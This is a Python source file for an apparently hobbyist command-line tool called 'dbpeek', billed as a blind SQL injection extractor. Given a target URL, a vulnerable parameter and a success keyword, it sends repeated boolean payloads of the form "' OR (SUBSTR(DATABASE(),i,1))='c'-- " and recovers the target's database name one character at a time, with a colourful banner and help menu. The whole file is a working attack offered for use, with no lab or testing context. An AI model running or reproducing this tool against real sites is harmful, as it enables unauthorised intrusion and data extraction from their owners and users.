import requests
import sys
import time

# ── Colour and Style Palette ──────────────────────────────────────────────────────
RST  = '\033[0m'
BOLD = '\033[1m'
DIM  = '\033[2m'
RED  = '\033[91m'
GRN  = '\033[92m'
BLU  = '\033[94m'
MAG  = '\033[95m'
CYN  = '\033[96m'
WHT  = '\033[97m'

# ── Banner ───────────────────────────────────────────────────────────────────
BANNER = f"""
{DIM}{'─' * 46}{RST}
{BOLD}{CYN}  ██████╗ ██████╗ ██████╗ ███████╗███████╗██╗  ██╗{RST}
{BOLD}{CYN}  ██╔══██╗██╔══██╗██╔══██╗██╔════╝██╔════╝██║ ██╔╝{RST}
{BOLD}{BLU}  ██║  ██║██████╔╝██████╔╝█████╗  █████╗  █████╔╝ {RST}
{BOLD}{BLU}  ██║  ██║██╔══██╗██╔═══╝ ██╔══╝  ██╔══╝  ██╔═██╗ {RST}
{BOLD}{MAG}  ██████╔╝██████╔╝██║     ███████╗███████╗██║  ██╗{RST}
{BOLD}{MAG}  ╚═════╝ ╚═════╝ ╚═╝     ╚══════╝╚══════╝╚═╝  ╚═╝{RST}
{DIM}{'─' * 46}{RST}
  {DIM}v1.1  |  by gsy  |  blind sql extractor{RST}
{DIM}{'─' * 46}{RST}
"""

# ── Help Menu ──────────────────────────────────────────────────────────────
HELP = f"""
{BOLD}{WHT}  USAGE{RST}
    python3 dbpeek.py {CYN}-u{RST} <url> {CYN}-p{RST} <param> {CYN}-s{RST} <keyword> {CYN}-l{RST} <length>

{BOLD}{WHT}  OPTIONS{RST}
    {CYN}-u{RST} {RST}  Target URL
              {DIM}example: http://site.com/search{RST}

    {CYN}-p{RST} {RST}  Vulnerable parameter
              {DIM}Network tab → Body/Request/Payload → "search=airpodspro" → search{RST}

    {CYN}-s{RST} {RST}  Success keyword (the word that comes after a succesful login)
              {DIM}example: If the succes message is "Welcome back!" → -s Welcome{RST}

    {CYN}-l{RST} {RST}  Max character lenght {DIM}(default: 20){RST}

    {CYN}-h{RST} {RST}  Shows help menu

{BOLD}{WHT}  EXAMPLE{RST}
    {DIM}python3 dbpeek.py -u http://site.com/search -p search -s Welcome -l 15{RST}

{DIM}{'─' * 46}{RST}
"""

# ── Functions ────────────────────────────────────────────────────
def tag(color, label, msg):
    print(f"  {color}{BOLD}[{label}]{RST}  {msg}")

def divider(char='─', width=46):
    print(f"{DIM}{char * width}{RST}")

def spinner_frame(n):
    frames = ['⠋','⠙','⠹','⠸','⠼','⠴','⠦','⠧','⠇','⠏']
    return frames[n % len(frames)]

def get_arg(flag, default=None):
    """sys.argv'den -flag değerini çeker."""
    if flag in sys.argv:
        i = sys.argv.index(flag)
        if i + 1 < len(sys.argv):
            return sys.argv[i + 1]
    return default

# ── Main Function ────────────────────────────────────────────────────────────
def main():
    print(BANNER)

    if len(sys.argv) == 1 or "-h" in sys.argv or "--help" in sys.argv:
        print(HELP)
        sys.exit(0)

    url     = get_arg("-u")
    param   = get_arg("-p")
    success = get_arg("-s")
    max_len = get_arg("-l", "20")

    # ── Missing Arg Control ───────────────────────────────────────────────
    missing = []
    if not url:     missing.append("-u (url)")
    if not param:   missing.append("-p (param)")
    if not success: missing.append("-s (success keyword)")

    if missing:
        for m in missing:
            tag(RED, "ERR", f"Missing argument: {WHT}{m}{RST}")
        print(f"\n  {DIM}python3 dbpeek.py -h{RST}\n")
        sys.exit(1)

    try:
        max_len = int(max_len)
    except ValueError:
        tag(RED, "ERR", f"-l must be a number!")
        sys.exit(1)

    # ── Target Info ──────────────────────────────────────────────────────
    divider()
    tag(CYN, 'TGT', f"{WHT}{url}{RST}")
    tag(CYN, 'PRM', f"{WHT}{param}{RST}")
    tag(CYN, 'KWD', f"{WHT}{success}{RST}")
    tag(CYN, 'LEN', f"{WHT}{max_len} chars max{RST}")
    divider()
    print()

    alphabet = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_"
    db_name  = ""
    spin_i   = 0
    start    = time.time()

    # ── Extraction Loop ───────────────────────────────────────────────────
    for i in range(1, max_len + 1):
        found_char = False

        for char in alphabet:
            payload = f"' OR (SUBSTR(DATABASE(),{i},1))='{char}'-- "
            data    = {param: payload}

            try:
                response = requests.post(url, data=data, timeout=5)

                spin = spinner_frame(spin_i)
                spin_i += 1

                sys.stdout.write(
                    f"\r  {CYN}{BOLD}{spin}{RST}  "
                    f"{DIM}pos {i:02d} → {RST}"
                    f"{RST}{char}{RST}   "
                    f"{DIM}found:{RST} {GRN}{BOLD}{db_name}{RST}   "
                )
                sys.stdout.flush()

                if success in response.text:
                    db_name   += char
                    found_char = True
                    break

            except requests.exceptions.Timeout:
                print(f"\n\n  {CYN}{BOLD}[WRN]{RST}  Request timed out, retrying…")

            except Exception as e:
                print(f"\n\n  {RED}{BOLD}[ERR]{RST}  {e}")
                sys.exit(1)

        if not found_char:
            break

    # ── Sonuç ────────────────────────────────────────────────────────────────
    elapsed = time.time() - start
    print(f"\r{' ' * 60}\r", end="")
    print()
    divider('═')

    if db_name:
        tag(GRN, 'OK ', f"{BOLD}Database  →  {GRN}{db_name}{RST}")
        tag(GRN, 'ELA', f"{WHT}{elapsed:.2f}s elapsed{RST}")
    else:
        tag(RED, 'ERR', f"Extraction failed, check keyword or payload.")

    divider('═')
    print()

if __name__ == "__main__":
    main()